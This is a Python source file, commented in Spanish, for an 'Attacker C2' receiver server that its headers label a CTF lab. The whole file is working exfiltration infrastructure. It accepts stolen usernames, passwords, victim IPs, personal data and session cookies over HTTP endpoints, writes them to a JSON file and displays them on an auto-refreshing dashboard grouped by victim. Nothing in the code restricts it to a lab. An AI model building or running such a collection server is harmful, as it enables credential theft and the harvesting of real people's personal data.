#!/usr/bin/env python3
"""
============================================================
 ATTACKER RECEIVER SERVER — CTF Lab
 Recibe y guarda datos exfiltrados del servidor víctima
============================================================
Uso:
    python3 receiver.py [--port 8888]

Endpoints:
    POST /collect       → Recibe credenciales capturadas
    POST /data          → Recibe datos personales / info del servidor
    GET  /log           → Ver todo lo recolectado
    GET  /              → Panel de control del atacante
============================================================
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
import json
import datetime
import os
import argparse

# ---- Almacenamiento en memoria y archivo ----
LOG_FILE = "captured_data.json"
captured = {"credentials": [], "personal_data": [], "sessions": [], "raw": []}

# Cargar datos previos si existen
if os.path.exists(LOG_FILE):
    with open(LOG_FILE) as f:
        try:
            captured = json.load(f)
        except:
            pass

def save_to_disk():
    with open(LOG_FILE, "w") as f:
        json.dump(captured, f, indent=2, ensure_ascii=False)

class ReceiverHandler(BaseHTTPRequestHandler):

    def log_message(self, format, *args):
        # Custom log format
        print(f"\033[90m[{datetime.datetime.now().strftime('%H:%M:%S')}]\033[0m {format % args}")

    def send_cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_cors()
        self.end_headers()

    def do_HEAD(self):
        self.send_response(200)
        self.send_cors()
        self.end_headers()

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path

        if path == "/":
            self.serve_panel()
        elif path == "/log":
            self.serve_log()
        elif path == "/resumen":
            self.serve_resumen()
        elif path == "/clear":
            captured["credentials"].clear()
            captured["personal_data"].clear()
            captured["sessions"].clear()
            captured["raw"].clear()
            save_to_disk()
            self.send_response(200)
            self.send_cors()
            self.end_headers()
            self.wfile.write(b'{"status": "cleared"}')
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path

        # Leer body
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length) if length else b""
        timestamp = datetime.datetime.now().isoformat()
        source_ip = self.client_address[0]

        try:
            data = json.loads(body)
        except:
            try:
                data = dict(x.split("=") for x in body.decode().split("&") if "=" in x)
            except:
                data = {"raw": body.decode()}

        # ---- Endpoint: captura de credenciales de login ----
        # Acepta captura simple o lote {"batch": [...]} (buffer del harvester)
        if path == "/collect":
            items = data.get("batch") if isinstance(data.get("batch"), list) else [data]
            for item in items:
                entry = {
                    "timestamp": timestamp,
                    "source_ip": source_ip,
                    "username": item.get("username", ""),
                    "password": item.get("password", ""),
                    "victim_ip": item.get("victim_ip", ""),
                    "user_agent": item.get("user_agent", ""),
                    "extra": item
                }
                captured["credentials"].append(entry)
            save_to_disk()

            print(f"\n\033[92m[+] {len(items)} CAPTURA(S) RECIBIDA(S)\033[0m")
            for entry in captured["credentials"][-len(items):]:
                print(f"    Usuario   : \033[93m{entry['username']}\033[0m  "
                      f"Password: \033[91m{entry['password']}\033[0m  "
                      f"IP: {entry['victim_ip']}")
            print(f"    Timestamp : {timestamp}\n")

            self.send_response(200)
            self.send_cors()
            self.end_headers()
            self.wfile.write(b'{"status": "ok"}')

        # ---- Endpoint: datos personales del servidor ----
        elif path == "/data":
            entry = {
                "timestamp": timestamp,
                "source_ip": source_ip,
                "data": data
            }
            captured["personal_data"].append(entry)
            save_to_disk()

            print(f"\n\033[94m[+] DATOS PERSONALES RECIBIDOS!\033[0m")
            print(f"    {json.dumps(data, indent=4)}\n")

            self.send_response(200)
            self.send_cors()
            self.end_headers()
            self.wfile.write(b'{"status": "ok"}')

        # ---- Endpoint: sesiones/cookies ----
        elif path == "/session":
            entry = {"timestamp": timestamp, "source_ip": source_ip, **data}
            captured["sessions"].append(entry)
            save_to_disk()
            print(f"\n\033[95m[+] SESIÓN/COOKIE CAPTURADA: {data}\033[0m\n")
            self.send_response(200)
            self.send_cors()
            self.end_headers()
            self.wfile.write(b'{"status": "ok"}')

        # ---- Endpoint genérico ----
        else:
            entry = {"timestamp": timestamp, "source_ip": source_ip, "path": path, "data": data}
            captured["raw"].append(entry)
            save_to_disk()
            self.send_response(200)
            self.send_cors()
            self.end_headers()
            self.wfile.write(b'{"status": "ok"}')

    def serve_log(self):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_cors()
        self.end_headers()
        self.wfile.write(json.dumps(captured, indent=2, ensure_ascii=False).encode())

    def serve_resumen(self):
        """Panel agrupado por matriculado (panel_viewer.build_panel)."""
        try:
            from panel_viewer import build_panel
            html_out = build_panel(captured)
        except Exception as e:
            html_out = f"<pre>Error generando panel: {e}</pre>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html_out.encode())

    def serve_panel(self):
        cred_count = len(captured["credentials"])
        data_count = len(captured["personal_data"])
        sess_count = len(captured["sessions"])

        cred_rows = ""
        for c in reversed(captured["credentials"]):
            cred_rows += f"""
            <tr>
                <td>{c['timestamp'][:19]}</td>
                <td><strong style='color:#e94560'>{c.get('username','')}</strong></td>
                <td><strong style='color:#f5a623'>{c.get('password','')}</strong></td>
                <td>{c.get('victim_ip','')}</td>
            </tr>"""

        data_rows = ""
        for d in reversed(captured["personal_data"]):
            data_rows += f"<tr><td>{d['timestamp'][:19]}</td><td><pre style='margin:0;font-size:11px'>{json.dumps(d['data'], indent=2, ensure_ascii=False)}</pre></td></tr>"

        html = f"""<!DOCTYPE html>
<html>
<head>
    <title>🎯 Attacker C2 — CTF Lab</title>
    <style>
        * {{ box-sizing: border-box; margin: 0; padding: 0; }}
        body {{ font-family: 'Courier New', monospace; background: #0a0a0a; color: #00ff41; padding: 20px; }}
        h1 {{ color: #e94560; margin-bottom: 20px; font-size: 24px; }}
        h2 {{ color: #f5a623; margin: 20px 0 10px; }}
        .stats {{ display: flex; gap: 20px; margin-bottom: 25px; }}
        .stat {{ background: #111; border: 1px solid #333; padding: 15px 25px; border-radius: 8px; text-align: center; }}
        .stat .num {{ font-size: 36px; font-weight: bold; color: #e94560; }}
        .stat .label {{ font-size: 12px; color: #888; }}
        table {{ width: 100%; border-collapse: collapse; background: #111; border-radius: 8px; overflow: hidden; }}
        th {{ background: #1a1a1a; padding: 10px; text-align: left; border-bottom: 1px solid #333; color: #f5a623; }}
        td {{ padding: 10px; border-bottom: 1px solid #1a1a1a; vertical-align: top; }}
        tr:hover td {{ background: #1a1a1a; }}
        .section {{ margin-bottom: 30px; }}
        .btn {{ background: #e94560; color: white; border: none; padding: 8px 16px; border-radius: 5px; cursor: pointer; text-decoration: none; font-family: monospace; }}
        .refresh {{ position: fixed; top: 20px; right: 20px; }}
    </style>
    <meta http-equiv="refresh" content="5">
</head>
<body>
    <h1>🎯 Attacker C2 — CTF Lab Receiver</h1>
    <p style='color:#666;margin-bottom:20px'>Auto-refresh cada 5s | <a href='/resumen' style='color:#f5a623'>📋 Panel por Matriculado</a> | <a href='/log' style='color:#00ff41'>Raw JSON</a> | <a href='/clear' style='color:#e94560'>Limpiar</a></p>

    <div class='stats'>
        <div class='stat'><div class='num'>{cred_count}</div><div class='label'>CREDENCIALES</div></div>
        <div class='stat'><div class='num'>{data_count}</div><div class='label'>DATOS PERSONALES</div></div>
        <div class='stat'><div class='num'>{sess_count}</div><div class='label'>SESIONES/COOKIES</div></div>
    </div>

    <div class='section'>
        <h2>🔑 Credenciales Capturadas</h2>
        <table>
            <tr><th>Timestamp</th><th>Usuario</th><th>Password</th><th>IP Víctima</th></tr>
            {cred_rows if cred_rows else "<tr><td colspan='4' style='color:#555'>Sin capturas aún...</td></tr>"}
        </table>
    </div>

    <div class='section'>
        <h2>👤 Datos Personales / Info del Servidor</h2>
        <table>
            <tr><th>Timestamp</th><th>Datos</th></tr>
            {data_rows if data_rows else "<tr><td colspan='2' style='color:#555'>Sin datos aún...</td></tr>"}
        </table>
    </div>
</body>
</html>"""
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(html.encode())

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=8888)
    args = parser.parse_args()

    print(f"""
\033[92m
╔══════════════════════════════════════════╗
║   🎯 CTF Lab — Attacker Receiver C2     ║
╠══════════════════════════════════════════╣
║  Panel:    http://0.0.0.0:{args.port}          ║
║  Creds:    POST /collect                 ║
║  Data:     POST /data                   ║
║  Sessions: POST /session                ║
║  Log:      GET  /log                    ║
╚══════════════════════════════════════════╝
\033[0m
Esperando datos exfiltrados...
""")
    server = HTTPServer(("0.0.0.0", args.port), ReceiverHandler)
    server.serve_forever()
